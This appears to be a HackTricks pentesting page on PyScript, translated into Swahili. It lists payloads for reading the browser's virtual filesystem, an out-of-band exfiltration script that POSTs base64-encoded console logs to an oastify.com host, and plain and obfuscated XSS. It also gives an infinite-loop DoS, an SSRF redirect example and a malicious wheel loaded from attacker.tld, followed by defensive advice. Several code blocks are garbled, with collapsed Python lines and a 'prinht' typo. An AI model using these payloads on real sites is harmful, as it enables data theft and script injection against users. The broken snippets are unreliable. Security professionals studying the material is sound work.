# Pyscript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mwongozo-wa-pyscript-pentesting"></span><span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>Mwongozo wa Kupima Usalama wa PyScript

PyScript ni mfumo mpya uliotengenezwa ili kuunganisha Python katika HTML, kwa hivyo unaweza kutumika pamoja na HTML. Katika mwongozo huu mfupi, utapata maelezo ya jinsi ya kutumia PyScript kwa madhumuni yako ya upimaji wa kupenya.

### <span class="translation-source-anchor" id="kudump--kupata-files-kutoka-kwenye-mfumo-wa-faili-wa-virtual-memory-wa-emscripten"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Kutupa / Kupata faili kutoka kwenye mfumo pepe wa faili wa kumbukumbu ya Emscripten:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Msimbo:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Matokeo:

![Mwongozo wa Pentesting wa PyScript - Kutupa / Kupata faili kutoka kwa mfumo pepe wa faili wa kumbukumbu ya Emscripten: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-ya-emscripten-virtual-memory-filesystem-ufuatiliaji-wa-console"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Utoaji wa Data wa OOB kutoka kwa mfumo pepe wa faili wa kumbukumbu ya Emscripten (ufuatiliaji wa console)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Msimbo:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Matokeo:

![Kutupa / Kupata faili kutoka kwa mfumo wa faili wa kumbukumbu pepe wa Emscripten - Utoaji wa Data wa OOB kutoka kwa mfumo wa faili wa kumbukumbu pepe wa Emscripten (ufuatiliaji wa dashibodi): Uandishi wa Hati wa Tovuti Mtambuka...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-kawaida"></span><span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Uandishi wa Hati wa Tovuti Mtambuka (Wa Kawaida)

Msimbo:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Matokeo:

![Utoaji wa data wa OOB kutoka mfumo wa faili wa kumbukumbu pepe wa Emscripten (ufuatiliaji wa dashibodi) - Cross Site Scripting (Kawaida): Cross Site Scripting (Python Iliyofichwa)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Cross Site Scripting (Python Iliyofichwa)

Msimbo:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Matokeo:

![Uandishi wa Hati wa Tovuti Mtambuka (Kawaida) - Uandishi wa Hati wa Tovuti Mtambuka (Python Iliyofichwa): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Uandishi wa Hati wa Tovuti Mtambuka (Ufichaji wa JavaScript)

Msimbo:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Matokeo:

![Cross Site Scripting (Python Iliyofichwa) - Cross Site Scripting (Ufichaji wa JavaScript): Shambulio la DoS (kitanzi kisicho na mwisho)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>Shambulio la DoS (kitanzi kisicho na mwisho)

Msimbo:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Matokeo:

![Cross Site Scripting (JavaScript Obfuscation) - Shambulio la DoS (Mzunguko usio na kikomo):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="vulnerabilities-na-techniques-mpya-2023-2025"></span><span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Udhaifu na mbinu mpya (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-kupitia-uncontrolled-redirects-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Server-Side Request Forgery kupitia uelekezaji upya usiodhibitiwa (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` hupuuza vigezo vya ombi `redirect` na `retries` vinapotumiwa na usafirishaji wa kivinjari wa Pyodide. Ikiwa mshambulizi anaweza kuathiri URL lengwa, msimbo unaweza kufuata uelekezaji upya wa vikoa tofauti hata unapoomba urllib3 izime uelekezaji huo, hivyo kudhoofisha ulinzi dhidi ya SSRF.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Sasisha hadi `urllib3 >= 2.5.0` kwa Node.js, lakini usitegemee urllib3 kuzima uelekezaji upya kwenye vivinjari; thibitisha au ruhusu tu anwani lengwa zilizo kwenye orodha kabla ya kutuma maombi badala yake.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="upakiaji-wa-packages-kiholela-na-supply-chain-attacks"></span><span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Upakiaji wa vifurushi holela na mashambulizi ya mnyororo wa ugavi

Usanidi wa Pyodide wa PyScript unakubali URL za wheel zozote katika `packages`; ikiwa mshambuliaji anaweza kurekebisha au kuingiza usanidi huo, uagizaji unaofuata unaweza kutekeleza Python inayodhibitiwa na mshambuliaji kwenye kivinjari cha mwathiriwa.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide inaweza kusakinisha wheel za Python safi kutoka URL zozote bila build ya WebAssembly ya kifurushi.<sup>[[6]](#references)</sup> Hakikisha usanidi huu unadhibitiwa na msanidi, ruhusu majina halisi ya vifurushi au URL pekee kupitia allow-list, na uthibitishe digesti za wheel za mbali wakati wa build au deployment.

### <span class="translation-source-anchor" id="mabadiliko-ya-output-sanitisation-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Mabadiliko ya usafishaji wa matokeo (2023+)

* Katika utekelezaji wa 2022.05.1 uliotumiwa na mifano ya zamani, `print()` huandika matokeo ya `text/plain` bila ku-escape HTML, hivyo huwa hatarishi kwa XSS.<sup>[[8]](#references)</sup>
* Kisaidizi cha sasa cha `display()` **hu-escape HTML kwa chaguomsingi** kwa mifuatano ya kawaida; markup ghafi lazima ifungwe ndani ya `pyscript.HTML()`.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Tumia `display()` kwa ingizo lisiloaminika na usipeleke mifuatano isiyoaminika kwa `HTML()`.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="defensive-best-practices"></span>Mbinu Bora za Kujilinda

* **Sasisha vifurushi** – tumia `urllib3 >= 2.5.0` katika Node.js na kagua kando dhana kuhusu uelekezaji upya wa kivinjari.<sup>[[4]](#references)</sup>
* **Zuia vyanzo vya vifurushi** – ruhusu majina ya PyPI yaliyo kwenye orodha iliyoruhusiwa au URL zinazoaminika mahususi, na uthibitishe digest za wheel za mbali wakati wa build au deployment.<sup>[[5]](#references)[[6]](#references)</sup>
* **Imarisha Content Security Policy** – kataza JavaScript ya ndani (`script-src 'self' 'sha256-…'`) ili vizuizi vya `<script>` vilivyodungwa visiweze kutekelezwa.
* **Kataza tagi za `<py-script>` / `<script type="py">` zinazotolewa na mtumiaji** – safisha HTML kwenye seva kabla ya kuionyesha tena kwa watumiaji wengine.
* **Tenga workers** – ikiwa huhitaji ufikiaji sawia wa DOM kutoka kwa workers, washa alama ya `sync_main_only` ili kuepuka `SharedArrayBuffer` na mahitaji yake yanayohusiana ya kichwa cha CORS.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [Nyaraka za PyScript Built-ins – `display` na `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - Sanaa ya Kuunganisha Udhaifu (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [Ilani ya usalama ya urllib3 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [Nyaraka za usanidi wa PyScript – vifurushi na `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Kupakia vifurushi](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [Utekelezaji wa `pyscript.py` wa PyScript 2022.05.1](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
